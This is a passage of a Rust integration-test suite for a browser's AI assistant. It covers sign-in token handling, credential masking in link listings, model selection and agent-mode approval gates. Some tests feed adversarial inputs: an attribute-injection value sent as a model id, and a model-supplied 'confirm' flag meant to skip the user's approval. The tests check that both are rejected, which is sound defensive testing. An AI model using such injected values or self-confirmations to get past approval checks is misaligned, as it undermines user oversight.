        "document.querySelector('.compose .signin').click(); return 'pressed';",
    );
    let signed_in = composer(&mut app, "signed in", &|c| c["account"].is_string());
    assert_eq!(
        signed_in,
        serde_json::json!({ "field": true, "setup": false, "hint": "", "button": "Sign In with ChatGPT", "account": "gpt-6.1-terra/medium", "out": "Sign Out" })
    );
    let s = app.until("the sign-in's tab is gone", |s| tabs(s).len() == 1);
    assert_eq!(tabs(&s)[0]["title"], "Shop", "{s}");
    if let Ok(path) = std::env::var("PW_SHOT") {
        app.call(Command::Screenshot {
            path: format!("{path}-signed.png"),
        });
    }
    assert_eq!(
        assistant_auth(|a| (a.exchanges, a.refused.clone())),
        (1, vec![]),
        "the code was traded once, and the provider had nothing to refuse"
    );
    // Kept in the profile, with nothing readable in the file.
    let mut file = None;
    for _ in 0..60 {
        file = assistant_account_file(app.profile());
        if file.is_some() {
            break;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
    let kept = std::fs::read_to_string(file.expect("the sign-in is kept in the profile")).unwrap();
    assert!(
        !kept.contains("CANARY") && !kept.contains("acct-fixture"),
        "sealed: {kept}"
    );
    // The page was told a model and a stand-in. No token, at its start or since.
    let told = ask(
        &mut app,
        "const boot = await (await fetch('strings.json')).text(); const all = boot + window.pwTold.join(''); \
         const m = JSON.parse(boot).model; return JSON.stringify([all.includes('CANARY'), all.includes('REFRESH'), window.pwTold.length > 0, m.provider, m.id, m.signed_in, m.stand_in.includes('pw-standin-')]);",
    );
    assert_eq!(
        told,
        r#"[false,false,true,"chatgpt","gpt-6.1-terra",true,true]"#
    );

    // The token is about to end. Two requests at once: renewed once, and both go out with the new one.
    assistant_auth(|a| a.expires_in = 3600);
    let both = ask(
        &mut app,
        &format!(
            "{ASSISTANT_REQUEST} return JSON.stringify(await Promise.all([one(boot.model.stand_in), one(boot.model.stand_in)]));"
        ),
    );
    assert_eq!(both, "[200,200]");
    let seen = assistant_seen();
    assert_eq!(seen.len(), before + 2);
    assert!(
        seen[before..]
            .iter()
            .all(|r| r.authorization.ends_with("ACCESS-CANARY-2")),
        "both requests carry the renewed token: {seen:?}"
    );
    assert_eq!(
        assistant_auth(|a| (a.renewals, a.refused.clone())),
        (1, vec![]),
        "renewed once"
    );

    // A question: answered by the provider's model, through the sign-in.
    let answer = ask(
        &mut app,
        "const input = document.querySelector('.compose textarea'); input.value = 'What does this page sell?'; \
         input.dispatchEvent(new Event('input')); document.querySelector('.compose .send').click(); \
         for (let i = 0; i < 300; i++) { await new Promise((r) => setTimeout(r, 40)); \
         if (document.querySelector('.compose .send').dataset.state === 'send' && (document.querySelector('.answer') || document.querySelector('.note'))) break; } \
         return (document.querySelector('.answer') || document.querySelector('.note') || {}).textContent || '';",
    );
    assert_eq!(answer, pw_stress::fixtures::ASSISTANT_ANSWER);
    assert_eq!(
        assistant_auth(|a| a.renewals),
        1,
        "a token with time left isn't renewed"
    );
    // (The account travels with pi's own request: read by the page from its stand-in.)
    let asked = assistant_seen().last().cloned().unwrap();
    assert!(
        asked.authorization.ends_with("ACCESS-CANARY-2") && asked.account == "acct-fixture",
        "{asked:?}"
    );

    // The provider takes the token back before its time: that request fails, and the next one goes out renewed.
    assistant_auth(|a| a.withdrawn = Some("ACCESS-CANARY-2".into()));
    let after = ask(
        &mut app,
        &format!(
            "{ASSISTANT_REQUEST} const first = await one(boot.model.stand_in); return JSON.stringify([first, await one(boot.model.stand_in)]);"
        ),
    );
    assert_eq!(after, "[401,200]");
    assert_eq!(assistant_auth(|a| a.renewals), 2);
    assert!(
        assistant_seen()
            .last()
            .unwrap()
            .authorization
            .ends_with("ACCESS-CANARY-3")
    );
    let profile = app.quit_keep_profile();

    // Another launch, straight after that renewal: signed in, with the renewed token, and no sign-in page.
    let mut app = App::launch_env_in(profile, &[&fx.url("/page?title=Later")], &env);
    app.wait(None, "finished", 0);
    open(&mut app);
    composer(&mut app, "still signed in", &|c| {
        c["account"] == "gpt-6.1-terra/medium" && c["field"] == true
    });
    assert_eq!(
        ask(
            &mut app,
            &format!("{ASSISTANT_REQUEST} return String(await one(boot.model.stand_in));")
        ),
        "200"
    );
    assert!(
        assistant_seen()
            .last()
            .unwrap()
            .authorization
            .ends_with("ACCESS-CANARY-3")
    );
    assert_eq!(
        assistant_auth(|a| (a.authorizes, a.exchanges, a.renewals, a.refused.clone())),
        (2, 1, 2, vec![])
    );
    assert_eq!(tabs(&app.state()).len(), 1);
    app.quit();
    stop.store(true, Ordering::SeqCst);
    if watched {
        assert_eq!(
            hits.load(Ordering::SeqCst),
            0,
            "nothing was ever requested from the redirect's address"
        );
    }
}

/// IT-358: how the assistant's sign-in ends other than well. The user refuses at the provider: the browser
/// takes that redirect too, and the panel says signing in didn't work. A provider page that sends the tab back by
/// script is taken like one that redirects. "Sign Out" forgets the sign-in here and in the profile, and what the
/// page held (a stand-in) gets nothing any more. A sign-in the provider no longer renews is forgotten, and the
/// panel is back at "sign in" rather than signed in to nothing.
#[test]
#[ignore]
fn it358_assistant_sign_in_refused_signed_out_withdrawn() {
    use pw_stress::fixtures::{AssistantAuth, assistant_auth, assistant_seen};
    let fx = Fixtures::start();
    assistant_auth(|a| *a = AssistantAuth::new("denied", 3600));
    let panel = |s: &Value| s["windows"][0]["assistant"].clone();
    let ask = |app: &mut App, js: &str| -> String {
        app.call(Command::AssistantCall { js: js.into() })
            .as_str()
            .unwrap_or_default()
            .to_string()
    };
    let composer = |app: &mut App, what: &str, check: &dyn Fn(&Value) -> bool| -> Value {
        let mut last = Value::Null;
        for _ in 0..120 {
            last = serde_json::from_str(&ask(app, ASSISTANT_COMPOSER)).unwrap_or(Value::Null);
            if check(&last) {
                return last;
            }
            std::thread::sleep(Duration::from_millis(50));
        }
        panic!("{what}: {last}");
    };
    let gone = |app: &App| {
        for _ in 0..60 {
            if assistant_account_file(app.profile()).is_none() {
                return true;
            }
            std::thread::sleep(Duration::from_millis(50));
        }
        false
    };
    let tabs = |s: &Value| {
        s["windows"][0]["tabs"]
            .as_array()
            .cloned()
            .unwrap_or_default()
    };
    let (auth, upstream) = (fx.url("/assistant/auth"), fx.url("/assistant/chatgpt"));
    let mut app = App::launch_env(
        &[&fx.url("/page?title=Shop")],
        &[
            ("PUROWSER_ASSISTANT", "1"),
            ("PUROWSER_ASSISTANT_AUTH", auth.as_str()),
            ("PUROWSER_ASSISTANT_UPSTREAM", upstream.as_str()),
        ],
    );
    app.wait(None, "finished", 0);
    app.call(Command::Click {
        control: "assistant".into(),
    });
    app.until("the panel's page is ready", |s| panel(s)["ready"] == true);
    composer(&mut app, "no model", &|c| c["hint"] == ASSISTANT_NO_MODEL);
    let sign_in = "document.querySelector('.compose .signin').click(); return 'pressed';";

    // The user says no at the provider: its redirect is taken (the tab goes), and the panel says so.
    ask(&mut app, sign_in);
    let refused = composer(&mut app, "refused at the provider", &|c| {
        c["hint"] == "Signing in didn't work. Try again."
    });
    assert_eq!(
        (refused["setup"].clone(), refused["account"].clone()),
        (Value::Bool(true), Value::Null)
    );
    app.until("the sign-in's tab is gone", |s| tabs(s).len() == 1);
    assert_eq!(
        assistant_auth(|a| (a.exchanges, a.refused.len())),
        (0, 0),
        "there was no code to trade"
    );

    // A provider page that sends the tab back by script: taken all the same. (This sign-in is about to end.)
    assistant_auth(|a| (a.mode, a.expires_in) = ("script", 1));
    ask(&mut app, sign_in);
    composer(&mut app, "signed in", &|c| {
        c["account"] == "gpt-6.1-terra/medium"
    });
    app.until("the sign-in's tab is gone", |s| tabs(s).len() == 1);
    assert_eq!(
        assistant_auth(|a| (a.exchanges, a.refused.clone())),
        (1, vec![])
    );
    for _ in 0..60 {
        if assistant_account_file(app.profile()).is_some() {
            break;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
    assert!(
        assistant_account_file(app.profile()).is_some(),
        "kept in the profile"
    );
    let stand_in = ask(
        &mut app,
        "return (await (await fetch('strings.json')).json()).model.stand_in;",
    );
    assert!(stand_in.contains("pw-standin-"), "{stand_in}");

    // "Sign Out": forgotten here and in the profile; the stand-in the page held gets nothing, and the provider
    // was never asked (the sign-in that was about to end isn't renewed for a request that is refused).
    let seen = assistant_seen().len();
    ask(
        &mut app,
        "document.querySelector('.compose .account .out').click(); return 'pressed';",
    );
    let out = composer(&mut app, "signed out", &|c| c["setup"] == true);
    assert_eq!(
        (out["hint"].as_str(), out["field"].clone()),
        (Some(ASSISTANT_NO_MODEL), Value::Bool(false))
    );
    assert!(gone(&app), "the profile's sign-in is removed");
    assert_eq!(
        ask(
            &mut app,
            &format!("{ASSISTANT_REQUEST} return String(await one('{stand_in}'));")
        ),
        "503"
    );
    assert_eq!(
        (assistant_seen().len(), assistant_auth(|a| a.renewals)),
        (seen, 0)
    );

    // Signed in again, then the provider withdraws the sign-in: the renewal is refused, the request gets nothing,
    // and the sign-in is forgotten. The panel is back at "sign in".
    assistant_auth(|a| a.mode = "redirect");
    ask(&mut app, sign_in);
    composer(&mut app, "signed in again", &|c| c["account"].is_string());
    assert_eq!(assistant_auth(|a| a.exchanges), 2);
    assistant_auth(|a| a.refuse_renewal = true);
    assert_eq!(
        ask(
            &mut app,
            &format!("{ASSISTANT_REQUEST} return String(await one(boot.model.stand_in));")
        ),
        "503"
    );
    composer(&mut app, "the withdrawn sign-in is forgotten", &|c| {
        c["setup"] == true && c["hint"] == ASSISTANT_NO_MODEL
    });
    assert!(gone(&app), "the profile's sign-in is removed");
    assert_eq!(
        assistant_auth(|a| (a.renewals, a.refused.clone())),
        (0, vec!["the sign-in was withdrawn".to_string()])
    );
    assert_eq!(
        assistant_seen().len(),
        seen,
        "no request reached the model provider"
    );
    app.quit();
}

/// IT-359: Paw finds where a page's links and buttons go. The page reading is the main content, and it
/// leaves the page's header, menus, footer, buttons and forms out: asked for a link there, or for a control that goes
/// somewhere only by script, the model had a name and no address. `page_links` gives every link and button the page
/// shows, where it is and where it goes when that can be known without running anything (a link, a form, an address
/// a control names for its script), and says plainly when there is none. It needs the same leave as reading the page,
/// gives full addresses (so does the page reading now), and masks the credentials in them.
#[test]
#[ignore]
fn it359_assistant_finds_where_links_go() {
    use serde_json::json;
    let fx = Fixtures::start();
    let ask = |app: &mut App, js: &str| -> String {
        app.call(Command::AssistantCall { js: js.into() })
            .as_str()
            .unwrap_or_default()
            .to_string()
    };
    let script = json!({ "tokens_per_second": 2000, "responses": [
        { "blocks": [{ "tool": "page_links", "args": { "query": "trial" } }], "stop": "toolUse" },
        { "blocks": [{ "text": "It goes to the trial page." }] },
    ] });
    let mut app = App::launch_env(
        &[&fx.url("/assistant/links")],
        &[("PUROWSER_ASSISTANT", "1")],
    );
    app.wait(None, "finished", 0);
    app.call(Command::AssistantScript { script });
    app.call(Command::Click {
        control: "assistant".into(),
    });
    app.until("the panel's page is ready", |s| {
        s["windows"][0]["assistant"]["ready"] == true
    });
    let links = "async (query) => { const r = await fetch('tool/page_links', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ query }) }); return [r.status, (await r.json()).text]; }";

    // Not allowed yet: the links are the page too.
    let refused = ask(
        &mut app,
        &format!(
            "const links = {links}; const asked = links(''); \
         for (let i = 0; i < 100 && !document.querySelector('.talk > .permit'); i++) await new Promise((r) => setTimeout(r, 40)); \
         document.querySelector('.talk > .permit [data-choice=refuse]').click(); return String((await asked)[0]);"
        ),
    );
    assert_eq!(refused, "403");
    ask(
        &mut app,
        "document.querySelector('.empty .permit [data-choice=once]').click(); return 'allowed';",
    );

    let base = fx.url("");
    let base = base.trim_end_matches('/');
    let all: Value = serde_json::from_str(&ask(
        &mut app,
        &format!("const links = {links}; return JSON.stringify(await links(''));"),
    ))
    .unwrap();
    assert_eq!(all[0], 200, "{all}");
    let text = all[1].as_str().unwrap();
    for line in [
        format!("- [header] link \"Start free trial\" -> {base}/trial"),
        format!("- [header] button \"Basket\" -> {base}/basket (opened by the page's script)"),
        format!("- [menu] link \"Pricing\" -> {base}/pricing"),
        format!("- [content] link \"manual\" -> {base}/docs/k-417"),
        format!(
            "- [content] link \"Download the spec sheet\" -> {base}/files/k-417.pdf (opened by the page's script)"
        ),
        format!("- [content] button \"Buy now\" -> {base}/buy/k-417 (opened by the page's script)"),
        format!(
            "- [content] button \"Contact sales\" -> {base}/sales (opened by the page's script)"
        ),
        "- [content] button \"Add to wish list\" -> no address: pressing it runs the page's script"
            .to_string(),
        format!("- [content] button \"Subscribe\" -> sends a form: POST {base}/subscribe"),
        format!("- [footer] link \"Terms\" -> {base}/terms"),
        "- [footer] link \"About the maker\" -> https://elsewhere.example/about (in a new tab)"
            .to_string(),
    ] {
        assert!(text.contains(&line), "missing {line:?} in:\n{text}");
    }
    // A credential in an address never reaches the model.
    assert!(!text.contains("Zq81mXv0Lr7TsK2pW9yN4bHc"), "{text}");
    assert!(
        text.contains(&format!(
            "- [footer] link \"Reset password\" -> {base}/account/reset?token="
        )),
        "{text}"
    );
    // Words to look for: only those.
    let some: Value = serde_json::from_str(&ask(
        &mut app,
        &format!("const links = {links}; return JSON.stringify(await links('pdf'));"),
    ))
    .unwrap();
    assert_eq!(
        some[1]
            .as_str()
            .unwrap()
            .lines()
            .filter(|l| l.starts_with("- "))
            .count(),
        1,
        "{some}"
    );
    // The page reading gives full addresses, with the same masking.
    let page = ask(
        &mut app,
        "return (await (await fetch('tool/read_page', { method: 'POST' })).json()).text;",
    );
    assert!(
        page.contains(&format!("[manual]({base}/docs/k-417)")),
        "{page}"
    );

    // ... and no credential in them, a bracket in the address or not.
    assert!(
        !page.contains("Hx7Qp2Lm9Vt4Rc8Wn3Kd") && !page.contains("Ab3Cd5Ef7Gh9Ij1Kl2Mn"),
        "{page}"
    );
    assert!(
        page.contains(&format!("[Claim the warranty]({base}/claim?code=0&token=")),
        "{page}"
    );
    assert!(
        page.contains(&format!(
            "[the history]({base}/wiki/Kettle_(appliance)?sig="
        )),
        "{page}"
    );

    // The model asks: the line in the chat says what it looked at, and it answers.
    let chat: Value = serde_json::from_str(&ask(&mut app, "const input = document.querySelector('.compose textarea'); input.value = 'Where does the trial button go?'; \
         input.dispatchEvent(new Event('input')); document.querySelector('.compose .send').click(); \
         for (let i = 0; i < 250 && !(document.querySelector('.compose .send').dataset.state === 'send' && document.querySelector('.talk .answer')); i++) await new Promise((r) => setTimeout(r, 40)); \
         return JSON.stringify({ notes: [...document.querySelectorAll('.talk .note:not(.took)')].map((n) => n.textContent), answers: [...document.querySelectorAll('.talk .answer')].map((n) => n.textContent) });")).unwrap();
    assert_eq!(
        chat["answers"],
        json!(["It goes to the trial page."]),
        "{chat}"
    );
    assert_eq!(
        chat["notes"],
        json!(["Looked at this page's links \u{b7} 1"]),
        "{chat}"
    );
    app.quit();
}

/// IT-360: the user chooses Paw's model and how hard it thinks. Under the composer: the provider's models and,
/// for the one chosen, the efforts it takes. The choice goes to the next request at once, the conversation goes on
/// with it, and the browser keeps it across launches. What the page sends is checked: no other id or effort is kept.
#[test]
#[ignore]
fn it360_assistant_model_and_effort_are_the_users() {
    use pw_stress::fixtures::assistant_seen;
    let fx = Fixtures::start();
    let ask = |app: &mut App, js: &str| -> String {
        app.call(Command::AssistantCall { js: js.into() })
            .as_str()
            .unwrap_or_default()
            .to_string()
    };
    let key = "eyJhbGciOiJub25lIn0.eyJodHRwczovL2FwaS5vcGVuYWkuY29tL2F1dGgiOnsiY2hhdGdwdF9hY2NvdW50X2lkIjoiYWNjdC10ZXN0LTcifX0.REAL-SECRET-360";
    let upstream = fx.url("/assistant/chatgpt");
    let env = [
        ("PUROWSER_ASSISTANT", "1"),
        ("PUROWSER_ASSISTANT_TEST_PROVIDER", "chatgpt"),
        ("PUROWSER_ASSISTANT_TEST_MODEL", "gpt-6.1-terra"),
        ("PUROWSER_ASSISTANT_TEST_KEY", key),
        ("PUROWSER_ASSISTANT_UPSTREAM", upstream.as_str()),
    ];
    let open = |app: &mut App| {
        app.call(Command::Click {
            control: "assistant".into(),
        });
        app.until("the panel's page is ready", |s| {
            s["windows"][0]["assistant"]["ready"] == true
        });
    };
    let pickers = "const m = document.querySelector('.account .model'), e = document.querySelector('.account .effort'); \
         return JSON.stringify({ model: m.value, effort: e.value, models: [...m.options].map((o) => o.value), efforts: [...e.options].map((o) => o.textContent), shown: !document.querySelector('.account').hidden });";
    let question = |text: &str, n: usize| {
        format!(
            "const input = document.querySelector('.compose textarea'); input.value = '{text}'; input.dispatchEvent(new Event('input')); \
             document.querySelector('.compose .send').click(); \
             for (let i = 0; i < 300 && !(document.querySelector('.compose .send').dataset.state === 'send' && document.querySelectorAll('.talk .answer').length >= {n}); i++) await new Promise((r) => setTimeout(r, 40)); \
             return String(document.querySelectorAll('.talk .answer').length);"
        )
    };
    let mut app = App::launch_env(&[&fx.url("/page?title=Shop")], &env);
    app.wait(None, "finished", 0);
    open(&mut app);
    let first: Value = serde_json::from_str(&ask(&mut app, pickers)).unwrap();
    assert_eq!(
        (
            first["model"].as_str(),
            first["effort"].as_str(),
            first["shown"].as_bool()
        ),
        (Some("gpt-6.1-terra"), Some("medium"), Some(true)),
        "{first}"
    );
    assert!(
        first["models"]
            .as_array()
            .unwrap()
            .iter()
            .any(|m| m == "gpt-6.2-sol"),
        "{first}"
    );
    assert_eq!(
        first["efforts"],
        serde_json::json!([
            "No reasoning",
            "Minimal",
            "Low",
            "Medium",
            "High",
            "Extra high",
            "Max"
        ])
    );
    let before = assistant_seen().len();
    assert_eq!(
        ask(&mut app, &question("What does this page sell?", 1)),
        "1"
    );
    let seen = assistant_seen();
    assert_eq!(
        (seen[before].model.as_str(), seen[before].effort.as_str()),
        ("gpt-6.1-terra", "medium")
    );

    // Another model, more effort: the next request asks for them, and the conversation goes on.
    ask(
        &mut app,
        "const m = document.querySelector('.account .model'); m.value = 'gpt-6.2-sol'; m.dispatchEvent(new Event('change')); return 'chosen';",
    );
    for _ in 0..60 {
        if ask(
            &mut app,
            "return document.querySelector('.account .model').value;",
        ) == "gpt-6.2-sol"
        {
            break;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
    ask(
        &mut app,
        "const e = document.querySelector('.account .effort'); e.value = 'high'; e.dispatchEvent(new Event('change')); return 'chosen';",
    );
    let mut now = Value::Null;
    for _ in 0..60 {
        now = serde_json::from_str(&ask(&mut app, pickers)).unwrap();
        if now["effort"] == "high" && now["model"] == "gpt-6.2-sol" {
            break;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
    assert_eq!(
        (now["model"].as_str(), now["effort"].as_str()),
        (Some("gpt-6.2-sol"), Some("high")),
        "{now}"
    );
    let before = assistant_seen().len();
    assert_eq!(ask(&mut app, &question("And the price?", 2)), "2");
    let seen = assistant_seen();
    assert_eq!(
        (seen[before].model.as_str(), seen[before].effort.as_str()),
        ("gpt-6.2-sol", "high")
    );
    assert!(
        seen[before].body_bytes > seen[before - 1].body_bytes,
        "the conversation went on: the second request carries the first"
    );

    // What the page sends is checked: nothing else is kept.
    ask(
        &mut app,
        "webkit.messageHandlers.pwAssistant.postMessage(JSON.stringify({ kind: 'choose_model', id: 'X\" onload', thinking: 'high' })); \
         webkit.messageHandlers.pwAssistant.postMessage(JSON.stringify({ kind: 'choose_model', id: 'gpt-6-luna', thinking: 'enormous' })); return 'sent';",
    );
    std::thread::sleep(Duration::from_millis(300));
    if let Ok(path) = std::env::var("PW_SHOT") {
        app.call(Command::Screenshot { path });
    }
    let kept: Value = serde_json::from_str(&ask(&mut app, pickers)).unwrap();
    assert_eq!(
        (kept["model"].as_str(), kept["effort"].as_str()),
        (Some("gpt-6.2-sol"), Some("high")),
        "{kept}"
    );
    let profile = app.quit_keep_profile();

    // Kept across launches.
    let mut app = App::launch_env_in(profile, &[&fx.url("/page?title=Later")], &env);
    app.wait(None, "finished", 0);
    open(&mut app);
    let later: Value = serde_json::from_str(&ask(&mut app, pickers)).unwrap();
    assert_eq!(
        (later["model"].as_str(), later["effort"].as_str()),
        (Some("gpt-6.2-sol"), Some("high")),
        "{later}"
    );
    app.quit();
}

/// IT-361: Paw acts in tabs of its own, with every tool outside agents get, and asks first only for what can't be
/// taken back. Ask mode only reads. In Agent mode with approvals "Ask First" (the default) ordinary steps go
/// without a question (clicks, typing, forms); a post, an upload, a request that sends data each wait for the user's
/// yes, shown with what would go, and a no does nothing. With "YOLO" nothing asks. Whatever the user chose, a
/// password field is never typed into (typing, a form fill). A screenshot comes to the model as an image. The model
/// never gets a way past a question: a confirmation it sends itself is dropped. No outside agent can take Paw's name.
#[test]
#[ignore]
fn it361_assistant_acts_as_far_as_the_mode_lets_it() {
    use pw_stress::fixtures::ASSISTANT_COMMENTS;
    let fx = Fixtures::start();
    ASSISTANT_COMMENTS.lock().unwrap().clear();
    let ask = |app: &mut App, js: &str| -> String {
        app.call(Command::AssistantCall { js: js.into() })
            .as_str()
            .unwrap_or_default()
            .to_string()
    };
    let mut app = App::launch(&[&fx.url("/page?title=Start")]);
    app.wait(None, "finished", 0);
    app.call(Command::Click {
        control: "assistant".into(),
    });
    app.until("the panel's page is ready", |s| {
        s["windows"][0]["assistant"]["ready"] == true
    });
    ask(
        &mut app,
        "const c = document.querySelector('.empty .permit [data-choice=once]'); if (c) c.click(); return 'ok';",
    );
    // A browser tool, as the page's model calls it: the whole result.
    let call = |app: &mut App, name: &str, args: Value| -> Value {
        let js = format!(
            "const r = await (await fetch('tool/browser', {{ method: 'POST', headers: {{ 'Content-Type': 'application/json' }}, body: JSON.stringify({{ name: {name:?}, arguments: {args} }}) }})).json(); return JSON.stringify(r);"
        );
        serde_json::from_str(&ask(app, &js)).unwrap()
    };
    let text_of = |r: &Value| -> String {
        r["content"]
            .as_array()
            .map(|c| {
                c.iter()
                    .filter_map(|c| c["text"].as_str())
                    .collect::<Vec<_>>()
                    .join("\n")
            })
            .unwrap_or_default()
    };
    let tool = |app: &mut App, name: &str, args: Value| -> (String, bool) {
        let r = call(app, name, args);
        (text_of(&r), r["isError"] == true)
    };
    let start = |app: &mut App, name: &str, args: Value| {
        let js = format!(
            "window.pwWaiting = fetch('tool/browser', {{ method: 'POST', headers: {{ 'Content-Type': 'application/json' }}, body: JSON.stringify({{ name: {name:?}, arguments: {args} }}) }}).then((r) => r.json()); return 'started';"
        );
        ask(app, &js);
    };
    let waited = |app: &mut App| -> (String, bool) {
        let v: Value = serde_json::from_str(&ask(app, "const r = await window.pwWaiting; return JSON.stringify([(r.content || []).map((c) => c.text).join('\\n'), !!r.isError]);")).unwrap();
        (v[0].as_str().unwrap_or_default().to_string(), v[1] == true)
    };
    let question = |app: &mut App| -> Option<Value> {
        for _ in 0..100 {
            let q = ask(
                app,
                "const c = document.querySelector('.talk > .ask'); return c ? JSON.stringify({ title: c.querySelector('h3').textContent, site: (c.querySelector('.where') || {}).textContent, what: (c.querySelector('.what') || {}).textContent, goes: (c.querySelector('pre') || {}).textContent || '', buttons: [...c.querySelectorAll('button')].map((b) => b.textContent) }) : '';",
            );
            if !q.is_empty() {
                return serde_json::from_str(&q).ok();
            }
            std::thread::sleep(Duration::from_millis(40));
        }
        None
    };
    let none_asked = |app: &mut App| {
        ask(
            app,
            "return String(document.querySelectorAll('.talk > .ask').length);",
        ) == "0"
    };
    let answer = |app: &mut App, choice: &str| {
        ask(
            app,
            &format!(
                "document.querySelector('.talk > .ask [data-choice={choice}]').click(); return 'answered';"
            ),
        );
    };
    let mode = |app: &mut App, m: &str| {
        ask(
            app,
            &format!("document.querySelector('.modes [data-mode={m}]').click(); return 'set';"),
        );
        std::thread::sleep(Duration::from_millis(150));
    };
    let approvals = |app: &mut App, a: &str| {
        ask(
            app,
            &format!(
                "webkit.messageHandlers.pwAssistant.postMessage(JSON.stringify({{ kind: 'approvals', approvals: '{a}' }})); return 'set';"
            ),
        );
        std::thread::sleep(Duration::from_millis(150));
    };
    let paw_title = |app: &mut App| -> String {
        let s = app.state();
        s["windows"][0]["tabs"]
            .as_array()
            .and_then(|t| t.iter().find(|t| t["owner"] == "agent:paw"))
            .and_then(|t| t["title"].as_str())
            .unwrap_or_default()
            .to_string()
    };

    // Two modes: Ask and Agent. Ask mode: no acting.
    assert_eq!(
        ask(
            &mut app,
            "return [...document.querySelectorAll('.modes button')].map((b) => b.dataset.mode).join(',');"
        ),
        "ask,agent"
    );
    let (text, failed) = tool(
        &mut app,
        "open_page",
        serde_json::json!({ "url": fx.url("/assistant/shop") }),
    );
    assert!(failed && text.contains("Ask mode"), "{text}");

    // Agent mode, approvals "Ask First": ordinary steps don't ask.
    mode(&mut app, "agent");
    // A tool that works on threads of its own (read_pages reads side by side) carries who asked (without it, the assistant's call
    // came from nowhere on every page).
    let (text, failed) = tool(
        &mut app,
        "read_pages",
        serde_json::json!({ "urls": [fx.url("/page?title=Alpha"), fx.url("/page?title=Beta")] }),
    );
    assert!(
        !failed && text.contains("Alpha") && text.contains("Beta") && !text.contains("nowhere"),
        "{text}"
    );
    let (text, failed) = tool(
        &mut app,
        "open_page",
        serde_json::json!({ "url": fx.url("/assistant/shop") }),
    );
    assert!(!failed, "{text}");
    let page = text
        .split(|c: char| c.is_whitespace() || c == '(' || c == ')' || c == ',' || c == ':')
        .find(|w| {
            w.starts_with('p')
                && w.contains('.')
                && w[1..].chars().all(|c| c.is_ascii_digit() || c == '.')
        })
        .unwrap_or_else(|| panic!("no page id in {text}"))
        .to_string();
    let s = app.state();
    assert!(
        s["windows"][0]["tabs"]
            .as_array()
            .unwrap()
            .iter()
            .any(|t| t["owner"] == "agent:paw" && t["title"] == "Kettle shop"),
        "Paw's own tab: {s}"
    );
    let (text, failed) = tool(
        &mut app,
        "click",
        serde_json::json!({ "page": page, "selector": "#cart" }),
    );
    assert!(!failed, "{text}");
    app.until("the click happened", |s| {
        s["windows"][0]["tabs"].as_array().is_some_and(|t| {
            t.iter()
                .any(|t| t["owner"] == "agent:paw" && t["title"] == "In cart")
        })
    });
    let (text, failed) = tool(
        &mut app,
        "type",
        serde_json::json!({ "page": page, "selector": "#q", "text": "lid" }),
    );
    assert!(!failed, "{text}");
    assert!(none_asked(&mut app), "ordinary steps don't ask");
    // A screenshot comes as an image.
    let shot = call(&mut app, "screenshot", serde_json::json!({ "page": page }));
    assert!(
        shot["content"]
            .as_array()
            .unwrap()
            .iter()
            .any(|c| c["type"] == "image" && c["data"].as_str().is_some_and(|d| d.len() > 100)),
        "an image: {}",
        text_of(&shot)
    );

    // A password field: never, typed or filled in a form, and without a question.
    let (text, failed) = tool(
        &mut app,
        "type",
        serde_json::json!({ "page": page, "selector": "#pw", "text": "hunter2" }),
    );
    assert!(
        failed && text.contains("never types into a password field"),
        "{text}"
    );
    let (text, failed) = tool(
        &mut app,
        "fill_form",
        serde_json::json!({ "page": page, "fields": [{ "selector": "#user", "text": "ann" }, { "selector": "#secret", "text": "hunter2" }] }),
    );
    assert!(
        failed && text.contains("never types into a password field"),
        "{text}"
    );
    assert!(none_asked(&mut app));

    // Posting: what would go is shown; a no sends nothing; a confirmation of the model's own is no way past it.
    let (text, failed) = tool(
        &mut app,
        "type",
        serde_json::json!({ "page": page, "selector": "textarea", "text": "Lovely kettle." }),
    );
    assert!(!failed, "{text}");
    start(
        &mut app,
        "click",
        serde_json::json!({ "page": page, "selector": "form button", "confirm": true }),
    );
    let q = question(&mut app).expect("the post is asked");
    assert_eq!(q["title"], "This can't be taken back");
    assert_eq!(q["site"], "127.0.0.1");
    assert_eq!(q["what"], "Click “Post”", "{q}");
    assert_eq!(q["goes"], "“Comment”: Lovely kettle.");
    assert_eq!(q["buttons"], serde_json::json!(["Do It", "Refuse"]));
    answer(&mut app, "refuse");
    let (text, failed) = waited(&mut app);
    assert!(failed && text.contains("said no"), "{text}");
    std::thread::sleep(Duration::from_millis(300));
    assert!(
        ASSISTANT_COMMENTS.lock().unwrap().is_empty(),
        "nothing was posted"
    );

    // An upload: the files are named; a no uploads nothing.
    let file = app.profile().join("kettle-photo.txt");
    std::fs::write(&file, "not really a photo").unwrap();
    start(
        &mut app,
        "upload",
        serde_json::json!({ "page": page, "selector": "#photo", "files": [file.to_string_lossy()] }),
    );
    let q = question(&mut app).expect("the upload is asked");
    assert_eq!(q["what"], "Upload kettle-photo.txt", "{q}");
    answer(&mut app, "refuse");
    assert!(waited(&mut app).1);
    let held = tool(&mut app, "read", serde_json::json!({ "page": page }));
    let _ = held;
    // A request that sends data: its method, address and body are shown.
    start(
        &mut app,
        "send_request",
        serde_json::json!({ "method": "POST", "url": fx.url("/assistant/comment"), "body": "comment=From+a+request" }),
    );
    let q = question(&mut app).expect("the request is asked");
    assert_eq!(
        q["what"],
        format!("Send a POST request to {}", fx.url("/assistant/comment")),
        "{q}"
    );
    assert_eq!(q["goes"], "comment=From+a+request");
    answer(&mut app, "refuse");
    assert!(waited(&mut app).1);
    std::thread::sleep(Duration::from_millis(300));
    assert!(
        ASSISTANT_COMMENTS.lock().unwrap().is_empty(),
        "no request went"
    );
    // A request that only reads goes without a question.
    let (text, failed) = tool(
        &mut app,
        "send_request",
        serde_json::json!({ "url": fx.url("/page?title=Read") }),
    );
    assert!(!failed, "{text}");
    assert!(none_asked(&mut app));

    // YOLO: nothing asks (the password field still isn't typed into).
    approvals(&mut app, "yolo");
    let (text, failed) = tool(
        &mut app,
        "upload",
        serde_json::json!({ "page": page, "selector": "#photo", "files": [file.to_string_lossy()] }),
    );
    assert!(!failed, "{text}");
    let (text, failed) = tool(
        &mut app,
        "type",
        serde_json::json!({ "page": page, "selector": "textarea", "text": "Second kettle.", "clear": true }),
    );
    assert!(!failed, "{text}");
    let (text, failed) = tool(
        &mut app,
        "click",
        serde_json::json!({ "page": page, "selector": "form button" }),
    );
    assert!(!failed, "{text}");
    assert!(none_asked(&mut app), "YOLO asks nothing");
    for _ in 0..50 {
        if !ASSISTANT_COMMENTS.lock().unwrap().is_empty() {
            break;
        }
